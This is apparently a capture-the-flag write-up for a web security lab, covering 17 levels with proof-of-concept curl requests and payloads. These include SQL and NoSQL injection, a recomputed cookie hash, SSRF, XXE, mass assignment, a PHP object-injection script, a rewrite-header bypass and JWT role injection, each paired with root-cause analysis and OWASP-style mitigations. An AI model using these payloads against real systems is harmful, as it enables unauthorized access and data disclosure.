# Terraria PwnBox — Web Security Case Studies

**Author:** Mohammad Amin Asadi · **Environment:** [Terraria PwnBox](https://terraria.pwnbox-lab.com/) · **Format:** Educational web CTF

## Executive summary

The portfolio owner confirms completing the full 31-level challenge. This document examines the 17 selected levels for which prior notes were retained in the repository. For all remaining levels, see the [complete challenge reference](challenge-reference.md), which clearly distinguishes published accounts from the original case notes. The central theme is a failure to preserve trust boundaries: input changes meaning as it moves from HTTP into a parser, database, identity token, router, or downstream service. The objective is to explain the behavior and its security consequences, not to collect flags.

The strongest examples are the webhook validation discrepancy (L25), the token issuance flaw (L30), and the gateway-to-service parsing chain (L31). These illustrate why validating data at one layer is insufficient if another layer interprets it differently.

> **Scope and evidence.** This is a retrospective educational lab write-up, not a production assessment, an assertion of leaderboard rank, or a verified vulnerability disclosure. Results in this document are drawn from existing challenge notes; the editorial revision did not replay requests against the live lab or independently verify the reported 31-level completion. HTTP excerpts and source fragments are illustrative unless identified as recorded evidence. Original raw captures are not attached here. Some challenge-specific output and identifiers are redacted. No CVSS scores are assigned to lab outcomes.

## Case index

| Level | Security subject | Recorded outcome | Evidence boundary |
| :-- | :-- | :-- | :-- |
| 11 | Local archive processing | Automated traversal of nested ZIP layers | Offline utility |
| 13 | Sensitive file exposure | Data recovered from downloadable SQLite file | Notes; no database attached |
| 14 | Client-side integrity | Modified state accepted | Cookie example and recorded outcome |
| 15 | Exposed Git history | Historical debug information recovered | Notes; no repository dump |
| 16 | SQL injection | Progression after crafted form input | Redirect described; SQL implementation inferred |
| 18 | NoSQL operator injection | Progression after structured input | Redirect described; query implementation inferred |
| 20 | Type confusion / error disclosure | Stack trace disclosed application information | Exception described |
| 21 | SSRF | Internal service response returned | Recorded response excerpt |
| 22 | XXE | Local resource reflected | Exact successful body not retained in text |
| 23 | Mass assignment | Client-provided role accepted | Redirect described |
| 24 | Insecure deserialization | Object state influenced rendered output | Source excerpt and recorded outcome |
| 25 | SSRF / TOCTOU | Webhook destination validation mismatch | Narrative; timing capture unavailable |
| 26 | Routing trust | Route override accepted | Exact header unresolved in original notes |
| 27 | GraphQL information disclosure | Field suggestions revealed schema details | Example queries; no raw response attached |
| 28 | Input type confusion | Boolean OTP accepted | Success response described |
| 30 | Unsafe token issuance | Application-issued token with altered claims | Exact decoded token not attached |
| 31 | Parsing differential / authorization | Privileged lab record returned | Narrative and request excerpt; internal implementation inferred |

## Methodology

The original approach was predominantly black-box, with limited source-assisted analysis where the challenge exposed source code. Observations were organized around HTTP messages, parser behavior, input types, application state and the difference between expected and observed results.

The following model is used throughout the analysis:

```mermaid
flowchart LR
    A[Untrusted input] --> B[HTTP boundary]
    B --> C[Parsing and normalization]
    C --> D[Validation and authorization]
    D --> E[Application or downstream service]
    E --> F[Observable response]
```

A security control must apply to the representation actually used by the protected operation. The case studies distinguish **observed behavior**, **inferred root cause**, **demonstrated lab impact**, and **remediation**. Absence of a raw capture is treated as an evidence limitation, not an invitation to reconstruct a successful response.

## Level 11 — Automating a chain of nested ZIP archives

### Observation

The download button returned a ZIP archive that contained another ZIP archive. Repeating the manual extraction process was clearly the wrong approach; the useful part of the challenge was automating a deterministic local transformation.

### Approach

I downloaded the supplied archive and extracted one non-directory member per layer until the current file was no longer a ZIP archive. The helper in [`extract_nested_archives.py`](extract_nested_archives.py) does this locally, reports the layer count, and rejects unexpected archive layouts rather than blindly extracting arbitrary archive paths.

```bash
python3 extract_nested_archives.py ~/Downloads/flag.zip --output-dir ./work
```

### Why this is useful

This is a small example of choosing automation for repetitive **offline** work rather than sending a large number of requests to the target. It also demonstrates a useful defensive habit: archive extraction code should not trust member paths from an archive. The revised helper rejects unsafe names and special-file entries, streams extraction under configurable size limits, preserves the input, and refuses to overwrite existing outputs. The accompanying [regression tests](test_extract_nested_archives.py) were added during the assisted editorial revision, not during the original solve.

---

## Level 13 — Exposed SQLite database

### Observation

The page source referred to a database file. Following that clue revealed a downloadable SQLite database. This was not a database-injection problem; it was a **sensitive file exposure** problem.

### Analysis

I downloaded the file and inspected its schema before querying its contents:

```bash
file levels.db
sqlite3 levels.db '.tables'
sqlite3 levels.db '.schema levels'
sqlite3 -header -column levels.db 'SELECT * FROM levels;'
```

The `levels` table contained the information required to continue.

### Security lesson

A file's extension or location does not make it safe to publish. Database files, debug exports, backups, and configuration artifacts should not be placed in a web-accessible static directory unless they are intentionally public. Deployment packaging should explicitly exclude internal application data, and sensitive resources should be served only through authenticated, authorization-checked handlers.

---

## Level 14 — A client-controlled cookie protected by a recomputable MD5

### Observation

The `next-level` cookie contained two values separated by a dot:

```text
next-level=false.68934a3e9455fa72420237eb05902327
```

The second value was the MD5 digest of the first value, `false`. That suggested the application was checking a value-plus-checksum format rather than a server-authenticated token.

### Test

I calculated the digest for `true`:

```bash
printf %s 'true' | md5sum
# b326b5062b2f0e69046810717534cb09
```

Then, within the challenge, I sent the corresponding cookie value:

```http
Cookie: next-level=true.b326b5062b2f0e69046810717534cb09
```

The application accepted the modified state and advanced to the next level.

### Why it worked

A plain hash is not a keyed integrity mechanism. If the server accepts `MD5(value)` as proof that a value is trustworthy, anyone who can change the value can calculate the matching digest too. This is not an MD5 collision attack; it is a design flaw in using an unkeyed checksum for authenticity.

### Mitigation

Do not store authorization decisions in client-controlled cookies protected only by a plain hash. Keep security-critical state server-side, or use a vetted authenticated mechanism such as a correctly configured HMAC/signature over a canonical representation. Even then, validate authorization on the server for every protected operation.

---

## Level 15 — Recovering information from an exposed `.git` directory

### Observation

The clue about old history led me to test whether the application's `.git` metadata was publicly reachable. In the challenge, the repository could be reconstructed and inspected locally.

### Recorded approach

```bash
git-dumper 'https://terraria.pwnbox-lab.com/IxiEeIyrvb/.git/' recovered-repo
cd recovered-repo
git log --all --oneline --decorate
git show HEAD~1
```

The current revision did not tell the whole story. An earlier commit contained a debug note with the next route, even though a later commit indicated that the sensitive file had been removed.

### Why it matters

Deleting a secret from the current working tree does not erase it from Git history. Exposed repository metadata can disclose source code, internal routes, comments, deployment details, and credentials that were later removed.

### Defensive takeaway

Do not deploy `.git` metadata to public web roots. If a secret reaches repository history, remove it from the affected history where appropriate **and rotate the secret**; history rewriting alone does not invalidate a credential that may already have been copied.

---

## Level 16 — SQL injection in a secret check

### Observation

The form accepted a value named `secret`. A conventional value did not satisfy the check, so I tested whether the backend treated the input as SQL syntax rather than as data.

### Proof of concept

Within the CTF only, the following request caused the application to advance:

```bash
curl -i -sS -X POST \
  --data-urlencode "secret=' OR 1=1 -- -" \
  'https://terraria.pwnbox-lab.com/1xo4wdjuzR/'
```

The response's `Location` header identified the next route. The important evidence was not the payload itself; it was the change in server behavior after a single crafted input.

### Root cause

The result is consistent with untrusted input being concatenated into a SQL expression. The injected condition changes the query's logic, while the comment syntax attempts to neutralize the remainder of the original expression. The exact query is not visible from the black-box result, so I treat this as the demonstrated SQL-injection behavior rather than claiming to know the application's source-level implementation.

### Mitigation

Use parameterized queries or prepared statements. Do not attempt to solve SQL injection by removing a few suspicious characters; SQL values must be passed as data, not merged into query syntax. Apply least-privilege database permissions and return generic errors to clients.

---

## Level 18 — NoSQL operator injection through form parsing

### Observation

The previous level used a secret-check form, but the level's hint explicitly distinguished this gate from SQL. I inspected how the form parser represented an array-style parameter and tested whether the backend passed that structure into a NoSQL query.

### Proof of concept

```bash
curl -i -sS -X POST \
  --data-urlencode 'secret[$ne]=' \
  'https://terraria.pwnbox-lab.com/G1Pn3nPcD0/'
```

In PHP-style form parsing, `secret[$ne]=` can become a nested structure rather than a scalar string. If application code uses that structure directly as part of a MongoDB-style query, `$ne` may be interpreted as a query operator instead of literal user text. In this challenge, the response redirected to the following level.

### Root cause and mitigation

The trust boundary was crossed between the HTTP form parser and the database query builder. Validate the expected type, reject unexpected arrays for scalar fields, and construct database filters from server-controlled operators and validated scalar values. Do not pass a request object directly into a NoSQL query.

---

## Level 20 — Type confusion and verbose error disclosure

### Observation

The referral parameter was initially a string. The clue suggested that an invalid value would cause the application to explain too much, so I changed its type by using PHP's array-style query syntax:

```text
https://terraria.pwnbox-lab.com/O5pUC34bT7/?referral[]=FRIEND2024
```

### Evidence

The response contained a PHP `TypeError`: `trim()` expected a string but received an array. The stack trace also exposed function names and an argument containing the next route, revealing the information needed to proceed.

### What this demonstrates

Two weaknesses combined:

1. The input was not constrained to the expected scalar type before being passed to `trim()`.
2. A production-style error response exposed internal paths, function names, and application flow.

The exception alone did not establish arbitrary code execution. Its value in this challenge was **information disclosure** and a clue about the call chain.

### Mitigation

Validate input types at the request boundary, handle invalid input deliberately, and disable detailed exception/stack-trace output in production. Log diagnostic details server-side with a request identifier and return a generic client-facing error.

---

## Level 21 — SSRF to a loopback service

### Observation

The application accepted a URL, fetched it on the server, and embedded the fetched response in a data URI. That behavior suggested server-side request forgery (SSRF): the server, rather than my browser, was making the outbound request.

### Test

In the intentionally vulnerable lab, the following URL caused the application to fetch a service bound to loopback:

```text
http://127.0.0.1:8000/
```

The returned HTML contained a data URI:

```html
<img src="data:text/plain;base64,QnJhdm8hIE5leHQgbGV2ZWw6IC9GMmpxU25rbmRU" alt="Fetched preview">
```

I decoded the embedded text locally:

```bash
printf '%s' 'QnJhdm8hIE5leHQgbGV2ZWw6IC9GMmpxU25rbmRU' | base64 -d
```

It revealed the next route. This confirmed that the server-side fetch could reach a loopback service that was not exposed as an ordinary public endpoint.

### Impact boundary

The evidence proves access to a challenge-internal service on the tested port; it does **not**, by itself, prove access to every internal service or to cloud metadata. In a real application, the impact depends on reachable services, credentials, network segmentation, and what the fetcher returns to the requester.

### Mitigation

Prefer an allowlist of known destinations over arbitrary URLs. Parse and canonicalize URLs with a standard URL parser; validate scheme, hostname, resolved IPv4/IPv6 addresses, and redirects; and ensure the HTTP client connects to the validated destination rather than performing a second untrusted DNS lookup. Network egress controls provide an additional layer. See the [OWASP SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html).

---

## Level 22 — XXE through a different request content type

### Observation

The page asked whether I could read `/next.txt`. A normal form submission did not expose the intended behavior. The clue, combined with the XML-related backend response observed during testing, suggested that the endpoint parsed XML when the request's `Content-Type` and body were changed.

### Mechanism and evidence limitation

The relevant weakness was XML External Entity (XXE): if an XML parser accepts a `DOCTYPE` with an external entity and resolves it against a local resource, attacker-controlled XML can cause the server to read a resource and reflect its contents into the response.

A minimal payload has this general shape; the exact root element, field name, and file path must match the challenge's parser and are intentionally shown as placeholders here because the source notes retained the successful body only as a screenshot:

```xml
<?xml version="1.0"?>
<!DOCTYPE request [
  <!ENTITY next SYSTEM "file:///PATH/TO/next.txt">
]>
<request><name>&next;</name></request>
```

The relevant request change was to send an XML body with `Content-Type: application/xml`, rather than relying on the browser form's default `application/x-www-form-urlencoded` encoding. In the lab, resolving the entity caused the response to include the next route.

### Mitigation

Disable DTD processing and external entity resolution for untrusted XML. If XML is required, explicitly disable external DTD loading and XInclude as appropriate for the parser, and test the exact parser/version configuration. Do not rely on filtering strings such as `SYSTEM` or `DOCTYPE`. See the [OWASP XXE Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html).

---

## Level 23 — Mass assignment of a privileged role

### Observation

A normal registration request sent only a username, but the response reported both a username and a role. That suggested the backend was storing an object with fields beyond those the UI exposed.

### Proof of concept

```bash
curl -i -sS -X POST \
  --data-urlencode 'username=ctf-test-user' \
  --data-urlencode 'role=admin' \
  'https://terraria.pwnbox-lab.com/pX05n76YQs/'
```

The application accepted the caller-supplied `role` and returned a redirect to the next level. The security-relevant fact is that the role was a privileged field that should have been controlled by server-side authorization logic, not a client-submitted parameter.

### Root cause

This is consistent with mass assignment (also called autobinding): request fields are copied into an internal model without an explicit allowlist.

### Mitigation

Use request DTOs or explicit allowlists containing only client-editable fields. Set authorization-sensitive properties such as `role`, `isAdmin`, `verified`, and `approved` on the server after authorization checks. See the [OWASP Web Security Testing Guide: Mass Assignment](https://owasp.github.io/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Injection/20-Mass_Assignment).

---

## Level 24 — PHP object injection through `unserialize()`

### Observation

A source-code comment exposed a `show-source` switch. Reviewing the PHP source revealed that raw POST data was passed to `unserialize()` and then rendered by converting the resulting object to a string.

The relevant class contained private properties similar to:

```php
class LevelUp {
    private $message = '';
    private $showNext = false;

    function __construct($message) {
        $this->message = $message;
    }

    function __toString() {
        if ($this->showNext) {
            return "Bravo! Next level: {$_ENV['LEVEL_25']}";
        }
        return $this->message;
    }
}
```

### Object lifecycle and trust boundary

The application expected a `LevelUp` instance but accepted a serialized object from the requester. PHP's `unserialize()` reconstructs the object's state without invoking the normal constructor. Private-property names in the serialized representation are mangled as `\0ClassName\0property`; the property-name lengths count the embedded NUL bytes.

This challenge-specific payload set `showNext` to boolean `true`:

```python
import requests

url = "https://terraria.pwnbox-lab.com/z52i4523aA/"

class_name = "LevelUp"
message_property = f"\x00{class_name}\x00message"
show_next_property = f"\x00{class_name}\x00showNext"

payload = (
    f'O:7:"{class_name}":2:{{'
    f's:{len(message_property)}:"{message_property}";s:0:"";'
    f's:{len(show_next_property)}:"{show_next_property}";b:1;'
    f'}}'
)

response = requests.post(url, data=payload.encode("utf-8"), timeout=10)
print("HTTP", response.status_code)
print(response.text)
```

The rendered `__toString()` output then disclosed the next route. The demonstrated impact in this level was application-logic manipulation and information disclosure; this result does not establish remote code execution.

### Mitigation

Do not deserialize untrusted PHP data with `unserialize()`. Prefer a data-only format such as JSON for untrusted input and validate the expected schema. If legacy serialization is unavoidable, apply strict class restrictions and treat that as defense-in-depth, not as a substitute for trusting the input.

---

## Level 25 — SSRF allowlist bypass through DNS rebinding

### Observation

This level also accepted a webhook URL, but unlike Level 21 it checked the destination against an allowlist in the `8.8.8.0/24` range. A direct loopback URL was rejected. This was a useful example of why a URL allowlist needs to be enforced at the point of connection, not only when a URL is saved.

### Reasoning

In my recorded solve, I created a hostname under my control, initially pointed it at an address in the accepted `8.8.8.0/24` range, and saved that hostname as the webhook. Before pressing the challenge's **Test webhook** control, I changed the hostname's DNS record to `127.0.0.1`. The request to the internal service on port `3000` returned the next route.

This is a DNS-rebinding / time-of-check-to-time-of-use (TOCTOU) failure: the address validated when the webhook is saved is not necessarily the address used when the webhook later runs. DNS caching and TTL behavior can affect whether a reproduction succeeds, so the two requests and the DNS timing should be documented with evidence rather than described as a guaranteed one-shot technique.

I intentionally do not include a public rebinding hostname or a loop over candidate ports. Reproduce the behavior only within the CTF and retain your own Burp evidence of the save and trigger requests before publishing a fully copyable exploit.

### Mitigation

Validate the resolved IP address at connection time, including both A and AAAA records; pin the HTTP client to the validated address while preserving correct Host/SNI and certificate checks; revalidate every redirect and retry; and block loopback, private, link-local, and other prohibited ranges at the network layer. Domain-name allowlisting alone does not defeat DNS rebinding. See the [OWASP SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html).

---

## Level 26 — Trusting client-controlled URL rewrite headers

> Evidence status: provisional. The notes disagree about the exact accepted header; the recorded outcome needs a fresh capture before this can be presented as a verified reproduction.

### Observation

Directly requesting `/6t1ZLIMnFg/give_me` returned a denial message, but the challenge hinted that the desired resource could be reached without changing the visible URL. That suggested a difference between the public request path and the path trusted by an upstream proxy or application router.

### Test

The detailed solve notes recorded success after adding this request header to the request for the level's base path:

```http
X-Original-URL: /6t1ZLIMnFg/give_me
```

The notes describe a next-level response despite direct access being blocked. A second draft names `X-Rewrite-URL` instead. [Zyhomlay's published account, Level 26](https://medium.com/@Zyhomlay/terraria-ctf-challenge-write-up-ed00d029e18c) supports the latter variant. The original capture is still needed to establish which header was actually used in this portfolio's solve. Treat the example above as a disputed historical note rather than a verified reproduction.

### Root cause

A security decision was made using one path representation while another layer honored a client-controlled override header. Such disagreement can bypass routing or access-control checks when a reverse proxy, framework, and application do not share the same canonical request target.

### Mitigation

Strip client-supplied internal rewrite headers at the trust boundary. Configure the trusted proxy to set its own canonical routing metadata and ensure authorization is evaluated against the final normalized route. Do not treat an untrusted `X-Original-URL` or `X-Rewrite-URL` as proof that a request passed access control.

---

## Level 27 — GraphQL schema hints through field suggestions

### Observation

The endpoint stated that schema introspection was disabled, but GraphQL validation errors still suggested corrections for unknown field names. I used these errors to learn the schema incrementally.

### Example

A query with a near-miss field name:

```graphql
{ user(id: 1) { nam } }
```

returned an error suggesting `name`. A similar query using `levl` suggested `nextLevel`. I then queried the discovered field:

```graphql
{ user(id: 1) { name role nextLevel } }
```

The response included the `nextLevel` value for the challenge's user object.

### Why it matters

Disabling introspection does not make a schema secret if validation errors disclose field names. Field suggestions can reduce the effort required to discover the API's data model. However, schema disclosure alone is not necessarily an authorization vulnerability; the more consequential question is whether sensitive fields and objects are properly authorized for the caller.

### Mitigation

Enforce authorization in resolvers and service logic for every sensitive object and field. Consider suppressing overly helpful suggestions where schema confidentiality is a requirement, but do not rely on disabling introspection or suggestions as the primary access-control mechanism. See the [OWASP Web Security Testing Guide: GraphQL](https://wstg.owasp.org/latest/4-Web_Application_Security_Testing/12-API_Testing/99-GraphQL/).

---

## Level 28 — JSON Boolean versus form-string type confusion

### Observation

The OTP form rejected ordinary form values. The next clue suggested that the value's **type** mattered, not only its text. A form submission usually represents fields as strings; JSON can represent `true` as a boolean.

### Proof of concept

```bash
curl -i -sS -X POST \
  'https://terraria.pwnbox-lab.com/CbynzH3JXj/' \
  -H 'Content-Type: application/json' \
  --data '{"otp":true}'
```

The endpoint returned a success JSON response and the next route. This showed that the request parser and validation logic treated a JSON boolean differently from a string such as `"true"` or `"123456"`.

### Mitigation

Define a strict input schema and validate both type and value. An OTP endpoint should require a string matching the expected digit count and verify it against the issued, unexpired, single-use code. Never treat generic truthiness as successful OTP verification.

---

## Level 30 — JWT claim manipulation via unsafe JSON construction

### Observation

The login endpoint issued a signed JWT in a cookie. The token payload showed duplicate `role` keys: a caller-influenced value appeared before a hard-coded default role. Directly changing the JWT was ineffective because the server verified its signature; cracking the signing secret was not necessary to solve the challenge.

### Test and result

The following challenge request was successful:

```bash
curl -i -sS -X POST \
  --data 'username=demo&password=demo&role=admin%22%7D%2F%2F' \
  'https://terraria.pwnbox-lab.com/93O08P1YqD/'
```

The evidence was that the application itself issued a token containing the altered claim structure. This points to unsafe construction or interpretation of a JSON-like structure using raw input: the problem was upstream of JWT signing, not a successful cryptographic forgery of HS256.

Published accounts also differ on the input required to alter the role. See [the discrepancy review](challenge-reference.md#discrepancies-and-evidence-review). Without the decoded token and original capture, unsafe claim construction remains a plausible explanation, not a proven source-level mechanism. The exact behavior of duplicate keys and comment-like syntax depends on the implementation's parser. A robust report should show the observed token payload and successful response, rather than generalize that all JSON parsers accept this syntax.

### Mitigation

Build claims as a typed data structure and serialize them with a standard JSON library. Never interpolate user-controlled strings into raw JSON or JavaScript source. Set roles from server-side authorization state, reject duplicate keys where supported, and validate JWT integrity and claims according to a fixed server-side algorithm policy. See the [OWASP JWT Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_Cheat_Sheet.html).

---

## Level 31 — Duplicate JSON keys and downstream parameter pollution

### Observation

The final level used a gateway-style endpoint. After login, the frontend sent a JSON request similar to:

```http
POST /N5Ud7mGgfq/api/info
Content-Type: application/json

{"op":"getUser","id":"demo"}
```

The response disclosed information from a separate `users-svc` service. Changing `id` to `admin` did not work, but error messages revealed differences in how the downstream service interpreted `op`, `id`, and `_userKey`.

### Observation 1 — Operation parsing

A request with a duplicate `op` key and a numeric identifier returned the admin record in this challenge:

```json
{"op":"getUser","id":1,"op":"getUsers"}
```

The order and type of fields mattered. Duplicate JSON object member names are not a safe way to represent unambiguous data: parsers and downstream components may disagree about whether the first or last value wins.

### Observation 2 — Authorization error

Requesting the administrative username directly resulted in a `user key does not match` error. Adding a fragment-like `#` to the identifier changed the error to `_userKey cannot be blank`, indicating that the backend was deriving additional parameters from the identifier string.

### Observation 3 — Parameter interpretation and error leakage

A challenge-specific identifier value caused the downstream service to report that `_userKey` was an array containing the supplied value and an internal value. The error response also disclosed the expected `_userKey` comparison value. Using that value in the challenge's parsing context produced the privileged `teradmin` record and the final route.

The supplied notes show the following identifier structure (the lab key is redacted; this is not a copy-ready request):

```json
{
  "op": "getUser",
  "id": "teradmin&_userKey=[REDACTED_LAB_KEY]#"
}
```

This is specific to the challenge's gateway/backend parsing behavior. The `&` was not special JSON syntax; it became meaningful after the identifier was interpreted downstream as part of a parameter string. The `#` also affected that downstream interpretation. That is why this level is best understood as a **parsing differential / parameter-pollution chain**, compounded by verbose error disclosure and weak authorization boundaries—not simply as a generic duplicate-key bug.

### Defensive lessons

- Reject duplicate JSON keys at the API boundary or parse JSON once into a single, canonical representation.
- Pass structured arguments between services; do not concatenate user input into query strings.
- Validate each downstream parameter's type and cardinality. A field expected to be a scalar string must not silently become an array.
- Do not return assertions, expected secrets, internal service identifiers, or stack details in client-facing error responses.
- Enforce authorization in the service that owns the data, and bind the requested record to the authenticated identity using server-generated context.

---

## Summary: What I took away

The most valuable part of this challenge was not the number of payloads. It was seeing how small implementation choices interact:

1. **Parsing is part of the attack surface.** URL form parsing, JSON decoding, XML entity resolution, PHP serialization, and downstream query construction can each change the meaning of an input.
2. **Authorization belongs at the trusted boundary.** Client-controlled roles, rewrite headers, identifiers, and user keys must not independently grant access.
3. **One service's input is another service's output.** A gateway can validate a value one way while an internal service interprets it another way.
4. **Errors are evidence, but should not be a production interface.** A useful tester records what an error proves and avoids claiming more than the evidence supports.
5. **Automation should be scoped.** I used local automation for repetitive archive extraction; network checks should remain within the lab rules and be limited to the minimum needed to establish a hypothesis.

## Cross-case analysis: where the trust boundary breaks

The following synthesis is an analytical model of the documented behavior, not a reconstruction of the challenge's internal architecture.

| Comparison | Shared failure | Distinguishing factor |
| :-- | :-- | :-- |
| L14 vs. L30 | The application accepts identity-related state influenced by the client | L14 concerns authenticity of state; L30 concerns correctness of claims before signing. |
| L16 vs. L18 | User data acquires query semantics | SQL syntax and structured NoSQL values require different safeguards at the query boundary. |
| L21 vs. L25 | An outbound request reaches an unintended destination | L25 adds a validation-to-use discrepancy; the earlier level concerns unrestricted fetching. |
| L20 vs. L31 | Errors reveal internal state | L20 exposes a call chain; L31 combines information exposure with cross-service interpretation and authorization. |
| L23 vs. L24 | Internal object state becomes client-controlled | One involves request-to-model binding; the other reconstructs object state through serialization. |
| L26 vs. L31 | Two components disagree about the meaning of input | The affected representation is routing metadata in one case and structured service arguments in the other. |

### Evidence priorities for the advanced cases

For L25, the missing evidence is the original destination-validation and connection-time record, including timestamps. Without it, the timing mechanism remains a plausible interpretation of the reported outcome.

For L30, retain the redacted decoded claims and the corresponding application response. A successful login alone would not distinguish unsafe claim issuance from a verifier-side error.

For L31, retain the redacted gateway response and each distinct error category in the original sequence. These would help establish whether parsing disagreement, information disclosure and authorization failure are separate findings or parts of one chain. Internal source code would be needed to prove the precise downstream implementation.

For L26, confirm the exact header from the original capture; do not present competing header names as interchangeable proof.

## Review priorities and regression criteria

| Control | Expected secure behavior |
| :-- | :-- |
| Authentication and authorization | Untrusted role, state and object identifiers cannot override server-side decisions. |
| Input validation | Unexpected structured values and ambiguous representations are rejected consistently. |
| Outbound requests | The destination policy is enforced at the actual connection boundary. |
| Service integration | Gateway and downstream service agree on one canonical representation; authorization remains local to the data owner. |
| Error handling | Client responses omit internal details while retaining useful diagnostic context in protected logs. |
| Deployment | Internal data, repository metadata and debug artifacts remain outside public assets. |

These are proposed regression criteria, not tests claimed to have been executed.

## Editorial comparison and provenance

Public write-ups were reviewed during the editorial revision to compare navigation, coverage, and evidence presentation. They are independent resources, not evidence of the author's own solves. The case studies remain limited to levels present in the original notes.

- [JalalZadeh — Terraria Challenge solutions log](https://gist.github.com/jalallinux/10a7ee2864a441633f888b96b32acb20)
- [DehatiSec — Terraria CTF Challenge Write-up](https://medium.com/@elyas786dehaty/terraria-ctf-challenge-write-up-dd9c112fc6d9)

The comparison highlighted the value of per-level navigation and retained response screenshots. The [companion reference](challenge-reference.md) covers the remaining 14 levels with explicit attribution and flags contradictions; no additional solves or third-party screenshots are claimed as personal evidence.

## References

- [OWASP WSTG — Reporting](https://wstg.owasp.org/stable/5-Reporting/README/)

- [GitHub Docs — About README files](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/customizing-your-repository/about-readmes)
- [OWASP — SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [OWASP — XXE Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
- [OWASP — JWT Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_Cheat_Sheet.html)
- [OWASP WSTG — Mass Assignment](https://owasp.github.io/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Injection/20-Mass_Assignment)
- [OWASP WSTG — GraphQL](https://wstg.owasp.org/latest/4-Web_Application_Security_Testing/12-API_Testing/99-GraphQL/)
